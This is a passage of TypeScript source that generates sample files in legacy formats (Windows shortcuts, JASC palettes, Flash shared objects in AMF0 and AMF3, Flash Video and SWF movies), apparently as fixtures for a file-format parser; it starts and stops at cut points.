    // Or the network share: its name, and the drive letter it had; then the rest of the path.
    const net = [...u32(20 + share.length + 1 + 3), ...u32(3), ...u32(20), ...u32(20 + share.length + 1), ...u32(0x20000), ...ansi(share), ...ansi('Z:')];
    const rest = ansi(parts.join('\\'));
    const shareInfo = [...u32(28 + net.length + rest.length), ...u32(28), ...u32(2), ...u32(0), ...u32(0), ...u32(28), ...u32(28 + net.length), ...net, ...rest];
    const driveInfo = [...u32(infoSize), ...u32(28), ...u32(1), ...u32(28), ...u32(28 + volume.length), ...u32(0), ...u32(28 + volume.length + base.length), ...volume, ...base, 0];
    const linkInfo = share ? shareInfo : driveInfo;
    const string = (s: string) => [...u16(s.length), ...(old ? [...s].map((c) => c.charCodeAt(0)) : utf16(s))];
    // Flags: an ID list, link info, a name, a working folder, arguments, an icon, Unicode.
    const flags = 0x1 | 0x2 | 0x4 | 0x10 | 0x20 | 0x40 | (old ? 0 : 0x80);
    const folder = path.slice(0, path.lastIndexOf('\\'));
    const tracker = [...u32(0x60), ...u32(0xa0000003), ...u32(0x58), ...u32(0), ...padded('chimera-pc', 16)];
    // Droid: a volume ID and an object ID, then the same two at birth; the object ID a time-based (version 1) GUID, its last 6 bytes the card.
    const objectId = [1, 2, 3, 4, 5, 6, 0x07, 0x11, 0x80, 0x01, 0x00, 0x11, 0x22, 0x33, 0x44, 0x55];
    const droid = [...new Array(16).fill(0x77), ...objectId];
    return bytes(
        [...u32(0x4c), 0x01, 0x14, 0x02, 0, 0, 0, 0, 0, 0xc0, 0, 0, 0, 0, 0, 0, 0x46],
        u32(flags),
        u32(0x20),
        new Array(24).fill(0),
        u32(0),
        u32(0),
        u32(show),
        new Array(12).fill(0),
        idList,
        linkInfo,
        string(description),
        string(folder),
        string(args),
        string(icon),
        ...(old ? [] : [tracker, droid, droid, ...blocks.map(([signature, data]) => [...u32(data.length + 8), ...u32(signature), ...data]), u32(0)])
    );
}

/** A JASC palette, as Paint Shop Pro writes one: the EGA colors and a gray ramp of palette6, at 8 bits a channel. */
function jascPalette(): Uint8Array {
    const pal = palette6();
    const lines = ['JASC-PAL', '0100', '256'];
    for (let i = 0; i < 256; i++) lines.push([0, 1, 2].map((k) => (pal[i * 3 + k] << 2) | (pal[i * 3 + k] >> 4)).join(' '));
    return Uint8Array.from(text(`${lines.join('\r\n')}\r\n`));
}

// ---- Flash shared objects ----------------------------------------------------------------------------------------

const be16 = (v: number) => [(v >> 8) & 0xff, v & 0xff];
const f64be = (v: number) => {
    const b = new Uint8Array(8);
    new DataView(b.buffer).setFloat64(0, v);
    return Array.from(b);
};
/** AMF0's string: a 16-bit length and UTF-8. */
const utf0 = (s: string) => {
    const b = text(s);
    return [...be16(b.length), ...b];
};

/** AMF0 values ("Action Message Format -- AMF 0"), as Flash Player writes them. */
export const amf0 = {
    number: (v: number) => [0x00, ...f64be(v)],
    boolean: (v: boolean) => [0x01, v ? 1 : 0],
    string: (s: string) => [0x02, ...utf0(s)],
    object: (members: [string, number[]][]) => [0x03, ...members.flatMap(([k, v]) => [...utf0(k), ...v]), 0, 0, 0x09],
    null: () => [0x05],
    undefined: () => [0x06],
    reference: (n: number) => [0x07, ...be16(n)],
    ecmaArray: (length: number, members: [string, number[]][]) => [0x08, ...be32(length), ...members.flatMap(([k, v]) => [...utf0(k), ...v]), 0, 0, 0x09],
    array: (values: number[][]) => [0x0a, ...be32(values.length), ...values.flat()],
    date: (ms: number, zone: number) => [0x0b, ...f64be(ms), ...be16(zone & 0xffff)],
    xml: (s: string) => [0x0f, ...be32(text(s).length), ...text(s)],
    typed: (cls: string, members: [string, number[]][]) => [0x10, ...utf0(cls), ...members.flatMap(([k, v]) => [...utf0(k), ...v]), 0, 0, 0x09],
};

/** AMF3's variable-length integer: 7 bits a byte for up to three bytes, then 8. */
function u29(v: number): number[] {
    v &= 0x1fffffff;
    if (v < 0x80) return [v];
    if (v < 0x4000) return [(v >> 7) | 0x80, v & 0x7f];
    if (v < 0x200000) return [(v >> 14) | 0x80, ((v >> 7) & 0x7f) | 0x80, v & 0x7f];
    return [(v >> 22) | 0x80, ((v >> 15) & 0x7f) | 0x80, ((v >> 8) & 0x7f) | 0x80, v & 0xff];
}

/** AMF3 values ("Action Message Format -- AMF 3"). Strings, objects and classes are written new, or by their number (`ref`). */
export const amf3 = {
    /** A string where a name goes: new, or the number of one already written. */
    name: (s: string | number) => (typeof s === 'number' ? u29(s << 1) : [...u29((text(s).length << 1) | 1), ...text(s)]),
    undefined: () => [0x00],
    null: () => [0x01],
    boolean: (v: boolean) => [v ? 0x03 : 0x02],
    integer: (v: number) => [0x04, ...u29(v)],
    double: (v: number) => [0x05, ...f64be(v)],
    string: (s: string | number) => [0x06, ...amf3.name(s)],
    xmlDocument: (s: string) => [0x07, ...u29((text(s).length << 1) | 1), ...text(s)],
    date: (ms: number) => [0x08, 0x01, ...f64be(ms)],
    array: (dense: number[][], named: [string, number[]][] = []) => [0x09, ...u29((dense.length << 1) | 1), ...named.flatMap(([k, v]) => [...amf3.name(k), ...v]), 0x01, ...dense.flat()],
    /** An object of a class described here (`members` its sealed members' names) or by number, its values, and its dynamic members. */
    object: (cls: { name: string; members: string[]; dynamic: boolean } | number, values: number[][], dynamic: [string | number, number[]][] = []) => [
        0x0a,
        ...(typeof cls === 'number' ? u29((cls << 2) | 1) : [...u29((cls.members.length << 4) | (cls.dynamic ? 8 : 0) | 3), ...amf3.name(cls.name), ...cls.members.flatMap((m) => amf3.name(m))]),
        ...values.flat(),
        ...(typeof cls === 'number' || cls.dynamic ? [...dynamic.flatMap(([k, v]) => [...amf3.name(k), ...v]), 0x01] : []),
    ],
    reference: (marker: number, n: number) => [marker, ...u29(n << 1)],
    xml: (s: string) => [0x0b, ...u29((text(s).length << 1) | 1), ...text(s)],
    byteArray: (b: number[]) => [0x0c, ...u29((b.length << 1) | 1), ...b],
    vectorInt: (v: number[]) => [0x0d, ...u29((v.length << 1) | 1), 0, ...v.flatMap((n) => be32(n >>> 0))],
    vectorUint: (v: number[]) => [0x0e, ...u29((v.length << 1) | 1), 0, ...v.flatMap((n) => be32(n))],
    vectorNumber: (v: number[]) => [0x0f, ...u29((v.length << 1) | 1), 1, ...v.flatMap((n) => f64be(n))],
    vectorObject: (cls: string, values: number[][]) => [0x10, ...u29((values.length << 1) | 1), 0, ...amf3.name(cls), ...values.flat()],
    dictionary: (pairs: [number[], number[]][]) => [0x11, ...u29((pairs.length << 1) | 1), 0, ...pairs.flat(2)],
};

/**
 * A Flash shared object: the tag (type 2, its length as 32 bits), "TCSO", 00 04 00 00 00 00, the name, the AMF version,
 * then each variable (its name, in AMF0 a 16-bit length and UTF-8, in AMF3 an AMF3 string; its value; a byte 0).
 */
export function sharedObject(name: string, version: 0 | 3, variables: [string | number, number[]][], after: number[] = []): Uint8Array {
    const body = [...text('TCSO'), 0, 4, 0, 0, 0, 0, ...utf0(name), ...be32(version), ...variables.flatMap(([k, v]) => [...(version === 3 ? amf3.name(k) : utf0(k as string)), ...v, 0])];
    return Uint8Array.from([0x00, 0xbf, ...be32(body.length), ...body, ...after]);
}

/** 1997-04-23 14:02:10 UTC. */
const SAVED = Date.UTC(1997, 3, 23, 14, 2, 10);

/**
 * An ActionScript 2 save, in AMF0: a string, a number and a boolean; an object holding a reference to itself (#1, as
 * ActionScript 2 numbers it: the data is #0), an array, a sparse associative array, a date saved 5 hours west of UTC,
 * an XML document, an object of a class, a reference back to the first object, and undefined.
 */
export function as2SharedObject(): Uint8Array {
    return sharedObject('chimera-as2', 0, [
        ['name', amf0.string('Ace')],
        ['level', amf0.number(12)],
        ['alive', amf0.boolean(true)],
        [
            'player',
            amf0.object([
                ['x', amf0.number(1.5)],
                ['me', amf0.reference(1)],
            ]),
        ],
        ['items', amf0.array([amf0.string('sword'), amf0.string('shield')])],
        [
            'map',
            amf0.ecmaArray(3, [
                ['0', amf0.string('a')],
                ['2', amf0.string('c')],
                ['extra', amf0.null()],
            ]),
        ],
        ['saved', amf0.date(SAVED, 300)],
        ['layout', amf0.xml('<level id="1"/>')],
        ['hero', amf0.typed('Hero', [['hp', amf0.number(10)]])],
        ['again', amf0.reference(1)],
        ['nothing', amf0.undefined()],
    ]);
}

/**
 * An ActionScript 3 save, in AMF3: an integer and a double; an object of a class with sealed and dynamic members, and
 * another of the same class by its description's number, a member name by its string's number; an array with dense and
 * named elements, a date, a byte array of text, vectors of int, uint, Number and objects (references to the two
 * objects), a dictionary keyed by a string and by an object, XML, a reference back to the first object, and null.
 */
export function as3SharedObject(): Uint8Array {
    // Strings so far, by number: level 0, score 1, player 2, com.example.Player 3, name 4, health 5, Ace 6, title 7, Hero 8, enemy 9.
    const player = { name: 'com.example.Player', members: ['name', 'health'], dynamic: true };
    return sharedObject('chimera-as3', 3, [
        ['level', amf3.integer(12)],
        ['score', amf3.double(1234.5)],
        ['player', amf3.object(player, [amf3.string('Ace'), amf3.integer(100)], [['title', amf3.string('Hero')]])],
        ['enemy', amf3.object(0, [amf3.string('Orc'), amf3.integer(-30)], [[7, amf3.string('Brute')]])],
        ['inventory', amf3.array([amf3.string('sword'), amf3.string('shield')], [['gold', amf3.integer(50)]])],
        ['saved', amf3.date(SAVED)],
        ['notes', amf3.byteArray(text('Notes kept in a byte array.\n'))],
        ['scores', amf3.vectorInt([3, -1, 7])],
        ['ids', amf3.vectorUint([1, 4000000000])],
        ['speeds', amf3.vectorNumber([0.5, 2])],
        ['party', amf3.vectorObject('com.example.Player', [amf3.reference(0x0a, 0), amf3.reference(0x0a, 1)])],
        [
            'flags',
            amf3.dictionary([
                [amf3.string('a'), amf3.boolean(true)],
                [amf3.reference(0x0a, 0), amf3.integer(1)],
            ]),
        ],
        ['layout', amf3.xml('<level id="1"/>')],
        ['again', amf3.reference(0x0a, 0)],
        ['nothing', amf3.null()],
    ]);
}

// ---- Flash Video ----------------------------------------------------------------------------------------------------

/** A picture for the FLV sample: the test card in 16 colors of its own, as RGB, with `change` drawn over one block. */
export function flvPicture(width: number, height: number, shade: number, block: [number, number] | null = null): Uint8Array {
    const card = testCard(width, height);
    const rgb = new Uint8Array(width * height * 3);
    for (let i = 0; i < card.length; i++) {
        const v = card[i];
        rgb.set([(v * 17 + shade) & 255, (v * 53) & 255, (v * 97 + shade) & 255], i * 3);
    }
    if (block) for (let y = block[1] * 16; y < block[1] * 16 + 16; y++) for (let x = block[0] * 16; x < block[0] * 16 + 16; x++) rgb.set([255, 255, 255], (y * width + x) * 3);
    return rgb;
}

/**
 * A Screen Video frame (SWF 19, "Screen video bitstream format"): the block size and picture size (4 and 12 bits each,
 * width then height), then each 16 × 16 block from the bottom row of blocks up, left to right, as a 16-bit size and its
 * BGR pixels, zlib-compressed, from its bottom row up. A block not in `changed` is left out (size 0): it stays as it was.
 */
export function screenVideoFrame(rgb: Uint8Array, width: number, height: number, changed: ((bx: number, by: number) => boolean) | null = null): number[] {
    const out = [((16 / 16 - 1) << 4) | (width >> 8), width & 0xff, ((16 / 16 - 1) << 4) | (height >> 8), height & 0xff];
    const rows = Math.ceil(height / 16);
    for (let j = 0; j < rows; j++)
        for (let i = 0; i < Math.ceil(width / 16); i++) {
            // Blocks from the bottom: the block row j up from the picture's last row.
            const top = height - (j + 1) * 16;
            const by = rows - 1 - j;
            if (changed && !changed(i, by)) {
                out.push(0, 0);
                continue;
            }
            const pixels: number[] = [];
            for (let y = top + 15; y >= Math.max(0, top); y--)
                for (let x = i * 16; x < Math.min(width, i * 16 + 16); x++) {
                    const k = (y * width + x) * 3;
                    pixels.push(rgb[k + 2], rgb[k + 1], rgb[k]);
                }
            const packed = deflate(Uint8Array.from(pixels));
            out.push(...be16(packed.length), ...packed);
        }
    return out;
}

/** An FLV tag: its type, size, time (24 bits, then the 8 above), stream ID 0, its data, then its own size. */
export function flvTag(type: number, ms: number, body: number[]): number[] {
    const size = body.length;
    return [type, size >> 16, (size >> 8) & 0xff, size & 0xff, (ms >> 16) & 0xff, (ms >> 8) & 0xff, ms & 0xff, ms >>> 24, 0, 0, 0, ...body, ...be32(11 + size)];
}

/**
 * Flash Video: onMetaData (its length, size, frame rate, codecs and an index of its key frames, by place and time),
 * then three Screen Video frames at 10 a second, 64 × 48 (a key frame, a frame that changes one block, another key
 * frame), and 16-bit PCM sound at 11,025 Hz, mono, in two tags.
 */
export function flashVideo(): Uint8Array {
    const [w, h] = [64, 48];
    const frames: { ms: number; key: boolean; body: number[] }[] = [
        { ms: 0, key: true, body: screenVideoFrame(flvPicture(w, h, 0), w, h) },
        { ms: 100, key: false, body: screenVideoFrame(flvPicture(w, h, 0, [1, 1]), w, h, (bx, by) => bx === 1 && by === 1) },
        { ms: 200, key: true, body: screenVideoFrame(flvPicture(w, h, 40), w, h) },
    ];
    const tone = (from: number) => Array.from({ length: 1102 }, (_, i) => u16(Math.round(Math.sin(((from + i) * 2 * Math.PI * 440) / 11025) * 8000) & 0xffff)).flat();
    const metadata = (positions: number[]) =>
        flvTag(18, 0, [
            ...amf0.string('onMetaData'),
            ...amf0.ecmaArray(8, [
                ['duration', amf0.number(0.3)],
                ['width', amf0.number(w)],
                ['height', amf0.number(h)],
                ['framerate', amf0.number(10)],
                ['videocodecid', amf0.number(3)],
                ['audiocodecid', amf0.number(3)],
                ['metadatacreator', amf0.string('.chimera sample')],
                [
                    'keyframes',
                    amf0.object([
                        ['filepositions', amf0.array(positions.map((p) => amf0.number(p)))],
                        ['times', amf0.array([amf0.number(0), amf0.number(0.2)])],
                    ]),
                ],
            ]),
        ]);
    const layout = (positions: number[]) => {
        const out = [...text('FLV'), 1, 5, ...be32(9), ...be32(0), ...metadata(positions)];
        const keys: number[] = [];
        const tags: [number, number, number[]][] = [
            [9, frames[0].ms, [(1 << 4) | 3, ...frames[0].body]],
            [8, 0, [0x36, ...tone(0)]],
            [9, frames[1].ms, [(2 << 4) | 3, ...frames[1].body]],
            [8, 100, [0x36, ...tone(1102)]],
            [9, frames[2].ms, [(1 << 4) | 3, ...frames[2].body]],
        ];
        for (const [type, ms, body] of tags) {
            if (type === 9 && body[0] >> 4 === 1) keys.push(out.length);
            out.push(...flvTag(type, ms, body));
        }
        return { out, keys };
    };
    // The index's places are doubles, the same size whatever they are: lay it out once to find them.
    return Uint8Array.from(layout(layout([0, 0]).keys).out);
}

// ---- Flash movies -----------------------------------------------------------------------------------------------------

/** Bits, high first, as SWF packs its records; each new run (after `done`) starts on a byte. */
export class SwfBitWriter {
    readonly bytes: number[] = [];
    private bit = 0;
    ub(v: number, n: number): this {
        for (let i = n - 1; i >= 0; i--, this.bit++) {
            if (this.bit % 8 === 0) this.bytes.push(0);
            if (Math.floor(v / 2 ** i) % 2) this.bytes[this.bytes.length - 1] |= 0x80 >> (this.bit % 8);
        }
        return this;
    }
    sb(v: number, n: number): this {
        return this.ub(v < 0 ? 2 ** n + v : v, n);
    }
    /** Pads to a byte: what's written next starts on one. */
    done(): number[] {
        this.bit = Math.ceil(this.bit / 8) * 8;
        return this.bytes;
    }
}

/** How many bits a signed value takes (at least 2). */
export const swfBits = (...values: number[]) => values.reduce((most, v) => Math.max(most, (v < 0 ? (~v).toString(2).length : v.toString(2).length) + 1), 2);

/** RECT: 5 bits saying how many each value takes, then Xmin, Xmax, Ymin and Ymax, in twips. */
export const swfRect = (xMin: number, xMax: number, yMin: number, yMax: number) => {
    const n = swfBits(xMin, xMax, yMin, yMax);
    return new SwfBitWriter().ub(n, 5).sb(xMin, n).sb(xMax, n).sb(yMin, n).sb(yMax, n).done();
};

/** MATRIX: a scale and a rotation if given (16.16 fixed point), then the move, in twips. */
export const swfMatrix = (x: number, y: number, scale?: [number, number], rotate?: [number, number]) => {
    const w = new SwfBitWriter();
    for (const pair of [scale, rotate]) {
        w.ub(pair ? 1 : 0, 1);
        if (pair) {
            const [a, b] = pair.map((v) => Math.round(v * 65536));
            const n = swfBits(a, b);
            w.ub(n, 5).sb(a, n).sb(b, n);
        }
    }
    const n = x || y ? swfBits(x, y) : 0;
    w.ub(n, 5);
    if (n) w.sb(x, n).sb(y, n);
    return w.done();
};

/** CXFORMWITHALPHA (or CXFORM, without alpha): multiply terms in 256ths, then add terms, each if given. */
export const swfCxform = (multiply: number[] | null, add: number[] | null) => {
    const all = [...(multiply ?? []), ...(add ?? [])];
    const n = all.length ? swfBits(...all) : 1;
    const w = new SwfBitWriter()
        .ub(add ? 1 : 0, 1)
        .ub(multiply ? 1 : 0, 1)
        .ub(n, 4);
    for (const v of multiply ?? []) w.sb(v, n);
    for (const v of add ?? []) w.sb(v, n);
    return w.done();
};

/** A shape record: a style change (move, fills, line), a line (a move across and down) or a curve (control, then anchor). */
type ShapeRecord = { move?: [number, number]; fill0?: number; fill1?: number; line?: number } | { to: [number, number] } | { curve: [number, number, number, number] };

/** SHAPERECORDs, then the end record, bit-packed, padded to a byte. */
export function swfShapeRecords(records: ShapeRecord[], fillBits: number, lineBits: number): number[] {
    const w = new SwfBitWriter();
    for (const r of records) {
        if ('to' in r) {
            const [dx, dy] = r.to;
            const n = swfBits(dx, dy);
            w.ub(1, 1)
                .ub(1, 1)
                .ub(n - 2, 4);
            if (dx && dy) w.ub(1, 1).sb(dx, n).sb(dy, n);
            else
                w.ub(0, 1)
                    .ub(dx ? 0 : 1, 1)
                    .sb(dx || dy, n);
        } else if ('curve' in r) {
            const n = swfBits(...r.curve);
            w.ub(1, 1)
                .ub(0, 1)
                .ub(n - 2, 4);
            for (const v of r.curve) w.sb(v, n);
        } else {
            w.ub(0, 1)
                .ub(0, 1)
                .ub(r.line === undefined ? 0 : 1, 1)
                .ub(r.fill1 === undefined ? 0 : 1, 1)
                .ub(r.fill0 === undefined ? 0 : 1, 1)
                .ub(r.move ? 1 : 0, 1);
            if (r.move) {
                const n = swfBits(...r.move);
                w.ub(n, 5).sb(r.move[0], n).sb(r.move[1], n);
            }
            if (r.fill0 !== undefined) w.ub(r.fill0, fillBits);
            if (r.fill1 !== undefined) w.ub(r.fill1, fillBits);
            if (r.line !== undefined) w.ub(r.line, lineBits);
        }
    }
    return w.ub(0, 6).done();
}

/** A SWF tag: its code and length in 16 bits (a long header, with a 32-bit length, from 63 bytes or when asked), then its body. */
export const swfTag = (code: number, body: number[], long = false) =>
    body.length >= 63 || long ? [...u16((code << 6) | 0x3f), ...u32(body.length), ...body] : [...u16((code << 6) | body.length), ...body];

/** STRING: UTF-8 and a 0. */
const swfString = (s: string) => [...text(s), 0];
/** FIXED (16.16) and FIXED8 (8.8), little-endian. */
const fixed = (v: number) => u32(Math.round(v * 65536) >>> 0);
const fixed8 = (v: number) => u16(Math.round(v * 256) & 0xffff);
const s16 = (v: number) => u16(v & 0xffff);
const rgba = (r: number, g: number, b: number, a = 255) => [r, g, b, a];

/** A SWF: "FWS", the version, the file's length, the stage (a RECT, in twips), the frame rate (8.8) and count, then the tags. */
export function swfMovie(
    tags: number[][],
    { version = 10, frames = 1, width = 400, height = 300, rate = 24 }: { version?: number; frames?: number; width?: number; height?: number; rate?: number } = {}
): Uint8Array {
    const body = [...swfRect(0, width * 20, 0, height * 20), ...fixed8(rate), ...u16(frames), ...tags.flat(), ...swfTag(0, [])];
    return Uint8Array.from([...text('FWS'), version, ...u32(8 + body.length), ...body]);
}

/** A u30 (and u32) of ABC: 7 bits per byte, low first. */
const u30 = (v: number) => {
    const out: number[] = [];
    do {
        out.push((v & 0x7f) | (v > 0x7f ? 0x80 : 0));
        v = Math.floor(v / 128);
    } while (v);
    return out;
};

/**
 * An abcFile (AVM2 Overview): one class, Main, extending flash.display.Sprite, with a variable greeting = "hello", its
 * script defining it, and three methods (the script's initializer, the class's and the constructor), each with a body.
 */
export function abcSample(): number[] {
    const strings = ['', 'Main', 'flash.display', 'Sprite', 'hello', 'greeting'];
    const body = (method: number, code: number[]) => [...u30(method), 1, 1, 0, 1, ...u30(code.length), ...code, 0, 0];
    return [
        ...u16(16),
        ...u16(46),
        0, // integers
        0, // unsigned integers
        0, // numbers
        ...u30(strings.length + 1),
        ...strings.flatMap((s) => [...u30(text(s).length), ...text(s)]),
        3, // namespaces: the package "" and flash.display
        0x16,
        1,
        0x16,
        3,
        0, // namespace sets
        4, // multinames: Main, flash.display::Sprite, greeting
        0x07,
        1,
        2,
        0x07,
        2,
        4,
        0x07,
        1,
        6,
        3, // methods: the script's, the class's, the constructor
        ...[0, 1, 2].flatMap(() => [0, 0, 0, 0]),
        0, // metadata
        1, // classes: Main extends Sprite, sealed, constructor 2, a variable greeting:* = "hello"
        1,
        2,
        0x01,
        0,
        2,
        1,
        3,
        0x00,
        0,
        0,
        5,
        0x01,
        1, // class_info: initializer 1, no traits
        0,
        1, // scripts: initializer 0, a class trait for Main
        0,
        1,
        1,
        0x04,
        1,
        0,
        3, // method bodies
        ...body(0, [0xd0, 0x30, 0x47]),
        ...body(1, [0xd0, 0x30, 0x47]),
        ...body(2, [0xd0, 0x30, 0xd0, 0x49, 0x00, 0x47]),
    ];
}

/** A font's glyph: a square or triangle filled with fill 1, in the font's units. */
const glyphShape = (records: ShapeRecord[]) => [0x10, ...swfShapeRecords(records, 1, 0)];

/**
 * An ActionScript 3 movie (SWF 10): a shape with a solid fill, a gradient and a line, drawn with lines and a curve;
 * a lossless bitmap and a shape filled with it; a font (DefineFont3) of two glyphs with its layout, kerning, alignment
 * zones and name; a text in it, with its rendering settings; a text field; a sound (16-bit PCM) and its start; a morph
 * shape; a sprite with a scaling grid; a button with a filter, a blend mode and an action; the class of the movie and
 * its ABC; a frame label and scene; and objects placed with filters, a blend mode, a color transform.
 */
export function flashMovie(): Uint8Array {
    const shape = [
        ...u16(1),
        ...swfRect(0, 2000, 0, 1000),
        2,
        ...[0x00, ...rgba(255, 0, 0)],
        ...[0x10, ...swfMatrix(1000, 500, [0.0610352, 0.0610352]), 0x02, 0, ...rgba(255, 255, 0), 255, ...rgba(0, 0, 255, 128)],
        1,
        ...[...u16(40), ...rgba(0, 0, 0)],
        0x21,
        ...swfShapeRecords([{ move: [0, 0], fill0: 1, line: 1 }, { to: [2000, 0] }, { to: [0, 1000] }, { to: [-1000, 0] }, { curve: [-500, 0, -500, -500] }, { to: [0, -500] }, { fill0: 2 }], 2, 1),
    ];
    // 2 × 2 pixels, each a padding byte then RGB.
    const pixels = Uint8Array.from([0, 255, 0, 0, 0, 0, 255, 0, 0, 0, 0, 255, 0, 255, 255, 255]);
    const bitmap = [...u16(2), 5, ...u16(2), ...u16(2), ...zlibStored(pixels)];
    const bitmapShape = [
        ...u16(3),
        ...swfRect(0, 40, 0, 40),
        1,
        ...[0x41, ...u16(2), ...swfMatrix(0, 0, [20, 20])],
        0,
        0x10,
        ...swfShapeRecords([{ move: [0, 0], fill0: 1 }, { to: [40, 0] }, { to: [0, 40] }, { to: [-40, 0] }, { to: [0, -40] }], 1, 0),
    ];
    const glyphs = [
        glyphShape([{ move: [0, 0], fill0: 1 }, { to: [10240, -20480] }, { to: [10240, 20480] }, { to: [-20480, 0] }]),
        glyphShape([{ move: [0, -20480], fill0: 1 }, { to: [16384, 0] }, { to: [0, 20480] }, { to: [-16384, 0] }, { to: [0, -20480] }]),
    ];
    const offsets = [6, 6 + glyphs[0].length, 6 + glyphs[0].length + glyphs[1].length];
    const name = text('Chimera');
    const font = [
        ...u16(4),
        0x84,
        1,
        name.length,
        ...name,
        ...u16(2),
        ...offsets.flatMap(u16),
        ...glyphs.flat(),
        ...u16(65),
        ...u16(66),
        ...s16(18000),
        ...s16(4000),
        ...s16(1000),
        ...s16(20480),
        ...s16(17000),
        ...swfRect(0, 20480, -20480, 0),
        ...swfRect(0, 16384, -20480, 0),
        ...u16(1),
        ...[...u16(65), ...u16(66), ...s16(-1000)],
    ];
    // Two zone records, each an across and a down zone (FLOAT16: 0, 0.5 and 1 are 0x0000, 0x3800 and 0x3C00).
    const zones = [...u16(4), 0x40, ...[0, 1].flatMap(() => [2, ...u16(0), ...u16(0x3c00), ...u16(0x3800), ...u16(0x3800), 0x03])];
    const fontName = [...u16(4), ...swfString('Chimera Sans'), ...swfString('Public domain')];
    const glyphEntries = new SwfBitWriter().ub(0, 1).sb(256, 11).ub(1, 1).sb(200, 11).done();
    const text2 = [...u16(5), ...swfRect(0, 456, -240, 0), ...swfMatrix(0, 0), 1, 11, 0x8f, ...u16(4), ...rgba(0, 0, 0), ...s16(0), ...s16(240), ...u16(240), 2, ...glyphEntries, 0];
    const csm = [...u16(5), 0x50, ...f32(0), ...f32(0), 0];
    const editText = [...u16(6), ...swfRect(0, 2000, 0, 400), 0x85, 0x21, ...u16(4), ...u16(240), ...rgba(0, 0, 128), 0, ...u16(0), ...u16(0), ...u16(0), ...s16(40), 0, ...swfString('Hi')];
    const samples = Array.from({ length: 100 }, (_, i) => Math.round(Math.sin((i / 100) * 2 * Math.PI * 5) * 8000));
    const sound = [...u16(7), 0x32, ...u32(samples.length), ...samples.flatMap(s16)];
    const fills = [1, 0x00, ...rgba(0, 128, 0), ...rgba(0, 0, 255)];
    const lines = [1, ...u16(20), ...u16(60), ...rgba(0, 0, 0), ...rgba(255, 255, 255)];
    const startEdges = [0x11, ...swfShapeRecords([{ move: [0, 0], fill0: 1, line: 1 }, { to: [1000, 0] }, { to: [0, 1000] }, { to: [-1000, -1000] }], 1, 1)];
    const endEdges = [0x00, ...swfShapeRecords([{ move: [500, 500] }, { to: [500, 0] }, { to: [0, 500] }, { to: [-500, -500] }], 0, 0)];
    const morph = [...u16(8), ...swfRect(0, 1000, 0, 1000), ...swfRect(500, 1000, 500, 1000), ...u32(fills.length + lines.length + startEdges.length), ...fills, ...lines, ...startEdges, ...endEdges];
    const sprite = [...u16(9), ...u16(1), ...swfTag(26, [0x06, ...u16(1), ...u16(1), ...swfMatrix(100, 100)]), ...swfTag(1, []), ...swfTag(0, [])];
    const record = [0x3f, ...u16(1), ...u16(1), ...swfMatrix(0, 0), ...swfCxform(null, null), 1, 1, ...fixed(4), ...fixed(4), 0x08, 3];
    const button = [...u16(10), 0, ...u16(2 + record.length + 1), ...record, 0, ...u16(0), 0x08, 0x00, 0x07, 0x00];
    const filters = [
        2,
        ...[0, ...rgba(0, 0, 0, 128), ...fixed(4), ...fixed(4), ...fixed(Math.PI / 4), ...fixed(4), ...fixed8(1), 0x21],
        ...[2, ...rgba(255, 255, 0), ...fixed(6), ...fixed(6), ...fixed8(2), 0x21],
    ];
    return swfMovie([
        swfTag(69, [0x18, 0, 0, 0]),
        swfTag(
            77,
            swfString(
                '<rdf:RDF xmlns:rdf="http://www.w3.org/1999/02/22-rdf-syntax-ns#"><rdf:Description rdf:about=""><dc:title xmlns:dc="http://purl.org/dc/elements/1.1/">Chimera</dc:title></rdf:Description></rdf:RDF>'
            )
        ),
        swfTag(9, [0x33, 0x66, 0x99]),
        swfTag(86, [1, 0, ...swfString('Scene 1'), 1, 0, ...swfString('start')]),
        swfTag(32, shape),
        swfTag(20, bitmap),
        swfTag(2, bitmapShape),
        swfTag(75, font),
        swfTag(73, zones),
        swfTag(88, fontName),
        swfTag(33, text2),
        swfTag(74, csm),
        swfTag(37, editText),
        swfTag(14, sound),
        swfTag(46, morph),
        swfTag(39, sprite),
        swfTag(78, [...u16(9), ...swfRect(20, 180, 20, 180)]),
        swfTag(34, button),
        swfTag(82, [...u32(1), 0, ...abcSample()]),
        swfTag(76, [...u16(1), ...u16(0), ...swfString('Main')]),
        swfTag(43, swfString('start')),
        swfTag(70, [0x26, 0x07, ...u16(2), ...u16(9), ...swfMatrix(2000, 2000), ...swfString('clip'), ...filters, 3, 1]),
        swfTag(26, [0x06, ...u16(3), ...u16(5), ...swfMatrix(200, 2400)]),
        swfTag(26, [0x0e, ...u16(4), ...u16(6), ...swfMatrix(200, 3000), ...swfCxform([256, 256, 256, 192], null)]),
        swfTag(15, [...u16(7), 0x04, ...u16(2)]),
        swfTag(1, []),
    ]);
}

/** ActionScript 1 and 2's actions: a constant pool of two strings, a push of the first and a trace, then the end. */
const as2Actions = () => {
    const pool = [...u16(2), ...swfString('hello'), ...swfString('world')];
    return [0x88, ...u16(pool.length), ...pool, 0x96, ...u16(2), 0x08, 0x00, 0x26, 0x00];
};

/**
 * An ActionScript 2 movie (SWF 8) of two frames: a debugger's password and script limits; a font (DefineFont) and its
 * info (DefineFontInfo2), and a text in it; a shape; a button (DefineButton) with an action and a sound; an exported
 * shape; a sprite of two frames with its init actions; a streaming sound (16-bit PCM) in two blocks; a sprite placed
 * with a name and clip actions, a shape placed by PlaceObject and removed; actions with a constant pool; a labeled frame.
 */
export function flashMovieAs2(): Uint8Array {
    const square = (size: number) => [{ move: [0, 0], fill0: 1 }, { to: [size, 0] }, { to: [0, size] }, { to: [-size, 0] }, { to: [0, -size] }] as ShapeRecord[];
    const glyph = glyphShape(square(1024));
    const fontInfo = [...u16(1), 5, ...text('Arial'), 0x01, 1, ...u16(65)];
    const textBody = [
        ...u16(2),
        ...swfRect(0, 240, -240, 0),
        ...swfMatrix(0, 0),
        1,
        10,
        0x8f,
        ...u16(1),
        0,
        0,
        0,
        ...s16(0),
        ...s16(240),
        ...u16(240),
        1,
        ...new SwfBitWriter().ub(0, 1).sb(240, 10).done(),
        0,
    ];
    const shape = [...u16(3), ...swfRect(0, 200, 0, 200), 1, 0x00, 0, 128, 255, 0, 0x10, ...swfShapeRecords(square(200), 1, 0)];
    const samples = Array.from({ length: 100 }, (_, i) => Math.round(Math.sin((i / 50) * 2 * Math.PI * 3) * 6000));
    const sound = [...u16(5), 0x36, ...u32(samples.length), ...samples.flatMap(s16)];
    const clipActions = [...u16(0), 0x03, 0, 0, 0, ...[0x01, 0, 0, 0, ...u32(2), 0x07, 0x00], ...[0x02, 0, 0, 0, ...u32(2), 0x06, 0x00], ...u32(0)];
    return swfMovie(
        [
